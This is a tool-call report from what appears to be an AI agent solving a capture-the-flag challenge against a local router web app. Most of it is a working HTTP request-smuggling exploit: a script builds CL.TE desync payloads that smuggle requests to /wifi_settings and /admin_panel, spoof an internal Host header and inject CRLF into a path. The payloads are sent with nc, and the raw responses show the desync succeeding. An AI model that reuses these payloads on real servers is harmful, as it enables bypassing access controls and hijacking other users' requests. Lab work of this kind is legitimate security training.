# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4-5
- **Identifier**: smuggle_wifi_post_trigger
- **Call ID**: 3JFrE1wH1rKNcPLbaLeABVxlxPJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: "#!/bin/bash\n# CL.TE smuggling is CONFIRMED (3 responses from 2 requests).\n# Now smuggle POST /wifi_settings to trigger the internal service call\n# and observe if the internal response is visible in the desynced stream.\n# Also: try HTTP/1.0 based smuggling, and smuggle with different methods.\n\nTARGET=\"127.0.0.1 32852\"\nTIMEOUT=5\n\ncat > /tmp/smuggle2.py << 'PYEOF'\nimport sys\n\ndef make_smuggle_post_wifi():\n    \"\"\"CL.TE: smuggle POST /wifi_settings to trigger internal service call\"\"\"\n    smuggled = b\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: 18\\r\\nCookie: session=lv2tLZYJAhjS7KNYPyNgZaBiF5AT0Hq0zEfSYZoF0\\r\\n\\r\\nssid=FLAGCHECK123\\r\\n\"\n    chunk_body = b\"0\\r\\n\\r\\n\" + smuggled\n    body_len = len(chunk_body)\n    \n    req = b\"POST / HTTP/1.1\\r\\n\"\n    req += b\"Host: 127.0.0.1:32852\\r\\n\"\n    req += b\"Transfer-Encoding: chunked\\r\\n\"\n    req += b\"Content-Length: \" + str(body_len).encode() + b\"\\r\\n\"\n    req += b\"Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\n\"\n    req += b\"\\r\\n\"\n    req += chunk_body\n    \n    # Follow-up to trigger desync observation\n    followup = b\"GET /login HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAccept: */*\\r\\n\\r\\n\"\n    return req + followup\n\ndef make_smuggle_admin_panel():\n    \"\"\"Smuggle GET /admin_panel with different Host header\"\"\"\n    smuggled = b\"GET /admin_panel HTTP/1.1\\r\\nHost: internal.router\\r\\nCookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\nAccept: */*\\r\\n\\r\\n\"\n    chunk_body = b\"0\\r\\n\\r\\n\" + smuggled\n    body_len = len(chunk_body)\n    \n    req = b\"POST / HTTP/1.1\\r\\n\"\n    req += b\"Host: 127.0.0.1:32852\\r\\n\"\n    req += b\"Transfer-Encoding: chunked\\r\\n\"\n    req += b\"Content-Length: \" + str(body_len).encode() + b\"\\r\\n\"\n    req += b\"Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\n\"\n    req += b\"\\r\\n\"\n    req += chunk_body\n    \n    followup = b\"GET /login HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAccept: */*\\r\\n\\r\\n\"\n    return req + followup\n\ndef make_smuggle_h10():\n    \"\"\"HTTP/1.0 based smuggle - simpler boundary, no keep-alive issues\"\"\"\n    smuggled = b\"GET /devices/wifi_chipset/status HTTP/1.0\\r\\nHost: internal.router\\r\\n\\r\\n\"\n    chunk_body = b\"0\\r\\n\\r\\n\" + smuggled\n    body_len = len(chunk_body)\n    \n    req = b\"POST / HTTP/1.0\\r\\n\"\n    req += b\"Host: 127.0.0.1:32852\\r\\n\"\n    req += b\"Transfer-Encoding: chunked\\r\\n\"\n    req += b\"Content-Length: \" + str(body_len).encode() + b\"\\r\\n\"\n    req += b\"Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\n\"\n    req += b\"\\r\\n\"\n    req += chunk_body\n    return req\n\ndef make_smuggle_with_hrs_in_path():\n    \"\"\"Smuggle request with CRLF in path targeting Flask debug mode\"\"\"\n    smuggled = b\"GET /wifi_settings%0d%0aX-HRS: proof HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\nAccept: */*\\r\\n\\r\\n\"\n    chunk_body = b\"0\\r\\n\\r\\n\" + smuggled\n    body_len = len(chunk_body)\n    \n    req = b\"POST / HTTP/1.1\\r\\n\"\n    req += b\"Host: 127.0.0.1:32852\\r\\n\"\n    req += b\"Transfer-Encoding: chunked\\r\\n\"\n    req += b\"Content-Length: \" + str(body_len).encode() + b\"\\r\\n\"\n    req += b\"Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\n\"\n    req += b\"\\r\\n\"\n    req += chunk_body\n    \n    followup = b\"GET /login HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAccept: */*\\r\\n\\r\\n\"\n    return req + followup\n\ndef make_desync_two_normal():\n    \"\"\"Send TWO smuggled requests to confirm desync pattern\"\"\"\n    smuggled1 = b\"GET /dashboard HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\nAccept: */*\\r\\n\\r\\n\"\n    smuggled2 = b\"GET /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\nAccept: */*\\r\\n\\r\\n\"\n    chunk_body = b\"0\\r\\n\\r\\n\" + smuggled1 + smuggled2\n    body_len = len(chunk_body)\n    \n    req = b\"POST / HTTP/1.1\\r\\n\"\n    req += b\"Host: 127.0.0.1:32852\\r\\n\"\n    req += b\"Transfer-Encoding: chunked\\r\\n\"\n    req += b\"Content-Length: \" + str(body_len).encode() + b\"\\r\\n\"\n    req += b\"Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0\\r\\n\"\n    req += b\"\\r\\n\"\n    req += chunk_body\n    \n    followup = b\"GET /login HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAccept: */*\\r\\n\\r\\n\"\n    return req + followup\n\nmode = sys.argv[1]\nif mode == \"wifi\":\n    sys.stdout.buffer.write(make_smuggle_post_wifi())\nelif mode == \"admin\":\n    sys.stdout.buffer.write(make_smuggle_admin_panel())\nelif mode == \"h10\":\n    sys.stdout.buffer.write(make_smuggle_h10())\nelif mode == \"hrspath\":\n    sys.stdout.buffer.write(make_smuggle_with_hrs_in_path())\nelif mode == \"desync2\":\n    sys.stdout.buffer.write(make_desync_two_normal())\nPYEOF\n\necho \"=== SMUGGLE POST /wifi_settings (triggers internal service) ===\"\npython3 /tmp/smuggle2.py wifi | timeout $TIMEOUT nc $TARGET 2>&1 | strings\necho \"\"\necho \"---\"\nsleep 2\n\necho \"=== SMUGGLE GET /admin_panel Host: internal.router ===\"\npython3 /tmp/smuggle2.py admin | timeout $TIMEOUT nc $TARGET 2>&1 | strings\necho \"\"\necho \"---\"\nsleep 2\n\necho \"=== SMUGGLE HTTP/1.0 (no keep-alive boundary) ===\"\npython3 /tmp/smuggle2.py h10 | timeout $TIMEOUT nc $TARGET 2>&1 | strings\necho \"\"\necho \"---\"\nsleep 2\n\necho \"=== SMUGGLE with CRLF-encoded path in smuggled request ===\"\npython3 /tmp/smuggle2.py hrspath | timeout $TIMEOUT nc $TARGET 2>&1 | strings | head -40\necho \"\"\necho \"---\"\nsleep 2\n\necho \"=== DESYNC TWO REQUESTS (confirm pattern) ===\"\npython3 /tmp/smuggle2.py desync2 | timeout $TIMEOUT nc $TARGET 2>&1 | grep -E \"HTTP/1.1|Content-Length|Set-Cookie|Location|flag|FLAG\" | head -30"
shell: ""
timeout: 30
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 30 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2411607377.sh
[info] Stdout(stream):
=== SMUGGLE POST /wifi_settings (triggers internal service) ===
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 02:45:42 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:45:42 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:45:42 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 3170
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #1a1a1a;
            color: white;
        }
        .container {
            margin-top: 100px;
        }
        .form-group label {
            color: white;
        }
        .btn-primary {
            background-color: #ff4444;
            border-color: #ff4444;
        }
        .btn-primary:hover {
            background-color: #cc0000;
            border-color: #cc0000;
        }
        .login-form {
            max-width: 300px;
            margin: auto;
            text-align: center;
            border: 1px solid #ff4444;
            border-radius: 10px;
            padding: 20px;
            background-color: #333333;
        }
        .router-logo {
            width: 100px;
            margin-bottom: 20px;
        }
        .router-title {
            font-size: 24px;
            margin-bottom: 20px;
        }
        .error-message {
            color: #ff4444;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-form">
            <svg width="80" height="80" fill="currentColor" class="bi bi-router router-logo" viewBox="0 0 16 16">
                <path d="M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707"/>
                <path d="M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0"/>
                <path d="M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z"/>
                <path d="M8.5 5.5a.5.5 0 1 1-1 0 .5.5 0 0 1 1 0"/>
              </svg>
            <h2 class="router-title">Router XYZ</h2>
            
                <div class="error-message">Invalid username.</div>
            
            <form method="POST" action="/login">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" class="form-control" id="username" name="username" required>
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" class="form-control" id="password" name="password" required>
                </div>
                <button type="submit" class="btn btn-primary btn-block mt-3">Login</button>
            </form>
        </div>
    </div>
</body>
</html>
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:45:42 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 3090
Cache-Control: public, max-age=0
Pragma: no-cache
Expires:
[info] Stdout(stream):
 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #1a1a1a;
            color: white;
        }
        .container {
            margin-top: 100px;
        }
        .form-group label {
            color: white;
        }
        .btn-primary {
            background-color: #ff4444;
            border-color: #ff4444;
        }
        .btn-primary:hover {
            background-color: #cc0000;
            border-color: #cc0000;
        }
        .login-form {
            max-width: 300px;
            margin: auto;
            text-align: center;
            border: 1px solid #ff4444;
            border-radius: 10px;
            padding: 20px;
            background-color: #333333;
        }
        .router-logo {
            width: 100px;
            margin-bottom: 20px;
        }
        .router-title {
            font-size: 24px;
            margin-bottom: 20px;
        }
        .error-message {
            color: #ff4444;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-form">
            <svg width="80" height="80" fill="currentColor" class="bi bi-router router-logo" viewBox="0 0 16 16">
                <path d="M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707"/>
                <path d="M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0"/>
                <path d="M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z"/>
                <path d="M8.5 5.5a.5.5 0 1 1-1 0 .5.5 0 0 1 1 0"/>
              </svg>
            <h2 class="router-title">Router XYZ</h2>
            
            <form method="POST" action="/login">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" class="form-control" id="username" name="username" required>
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" class="form-control" id="password" name="password" required>
                </div>
                <button type="submit" class="btn btn-primary btn-block mt-3">Login</button>
            </form>
        </div>
    </div>
</body>
</html>

---

[info] Stdout(stream):
=== SMUGGLE GET /admin_panel Host: internal.router ===
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 02:45:49 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:45:49 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:45:49 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 3170
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:45:49 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #1a1a1a;
            color: white;
        }
        .container {
            margin-top: 100px;
        }
        .form-group label {
            color: white;
        }
        .btn-primary {
            background-color: #ff4444;
            border-color: #ff4444;
        }
        .btn-primary:hover {
            background-color: #cc0000;
            border-color: #cc0000;
        }
        .login-form {
            max-width: 300px;
            margin: auto;
            text-align: center;
            border: 1px solid #ff4444;
            border-radius: 10px;
            padding: 20px;
            background-color: #333333;
        }
        .router-logo {
            width: 100px;
            margin-bottom: 20px;
        }
        .router-title {
            font-size: 24px;
            margin-bottom: 20px;
        }
        .error-message {
            color: #ff4444;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-form">
            <svg width="80" height="80" fill="currentColor" class="bi bi-router router-logo" viewBox="0 0 16 16">
                <path d="M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707"/>
                <path d="M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0"/>
                <path d="M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z"/>
                <path d="M8.5 5.5a.5.5 0 1 1-1 0 .5.5 0 0 1 1 0"/>
              </svg>
            <h2 class="router-title">Router XYZ</h2>
            
                <div class="error-message">Invalid username.</div>
            
            <form method="POST" action="/login">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" class="form-control" id="username" name="username" required>
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" class="form-control" id="password" name="password" required>
                </div>
                <button type="submit" class="btn btn-primary btn-block mt-3">Login</button>
            </form>
        </div>
    </div>
</body>
</html>
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02
[info] Stdout(stream):
:45:49 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 3090
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #1a1a1a;
            color: white;
        }
        .container {
            margin-top: 100px;
        }
        .form-group label {
            color: white;
        }
        .btn-primary {
            background-color: #ff4444;
            border-color: #ff4444;
        }
        .btn-primary:hover {
            background-color: #cc0000;
            border-color: #cc0000;
        }
        .login-form {
            max-width: 300px;
            margin: auto;
            text-align: center;
            border: 1px solid #ff4444;
            border-radius: 10px;
            padding: 20px;
            background-color: #333333;
        }
        .router-logo {
            width: 100px;
            margin-bottom: 20px;
        }
        .router-title {
            font-size: 24px;
            margin-bottom: 20px;
        }
        .error-message {
            color: #ff4444;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-form">
            <svg width="80" height="80" fill="currentColor" class="bi bi-router router-logo" viewBox="0 0 16 16">
                <path d="M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707"/>
                <path d="M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0"/>
                <path d="M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z"/>
                <path d="M8.5 5.5a.5.5 0 1 1-1 0 .5.5 0 0 1 1 0"/>
              </svg>
            <h2 class="router-title">Router XYZ</h2>
            
            <form method="POST" action="/login">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" class="form-control" id="username" name="username" required>
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" class="form-control" id="password" name="password" required>
                </div>
                <button type="submit" class="btn btn-primary btn-block mt-3">Login</button>
            </form>
        </div>
    </div>
</body>
</html>

---

[info] Stdout(stream):
=== SMUGGLE HTTP/1.0 (no keep-alive boundary) ===
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 02:45:56 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:45:56 GMT; HttpOnly; Path=/
Connection: close
Content-Type: text/html; charset=utf-8
<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

---

[info] Stdout(stream):
=== SMUGGLE with CRLF-encoded path in smuggled request ===
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 02:45:58 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:45:58 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>
HTTP/1.1 400 Bad Request
Server: mitmproxy 6.0.2
Connection: close
Content-Length: 318
Content-Type: text/html
<html>
            <head>
                <title>400 Bad Request</title>
            </head>
            <body>
            <h1>400 Bad Request</h1>
            <p>HttpSyntaxException(&quot;Bad HTTP request line: b&#x27;GET /wifi_settings%0d%0aX-HRS: proof HTTP/1.1&#x27;&quot;)</p>
            </body>
        </html>

---

[info] Stdout(stream):
=== DESYNC TWO REQUESTS (confirm pattern) ===

[info] Stdout(stream):
HTTP/1.1 405 METHOD NOT ALLOWED
Content-Length: 153
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:46:00 GMT; HttpOnly; Path=/
HTTP/1.1 200 OK
Content-Length: 3170
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:46:00 GMT; HttpOnly; Path=/
HTTP/1.1 200 OK
Content-Length: 3170
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:46:00 GMT; HttpOnly; Path=/
HTTP/1.1 200 OK
Content-Length: 3090

[info] Execution completed in 23s
[info] [SLOW EXECUTION: 23s] Python script took a while to complete.
[info] [ADVICE] For large data processing, save results to files for reuse across tasks:
[info]   - Data files: df.to_csv('/tmp/<name>.csv', index=False)
[info]   - Analysis results: json.dump(results, open('/tmp/results.json','w'), default=str)
``````````

## STDERR

(empty)
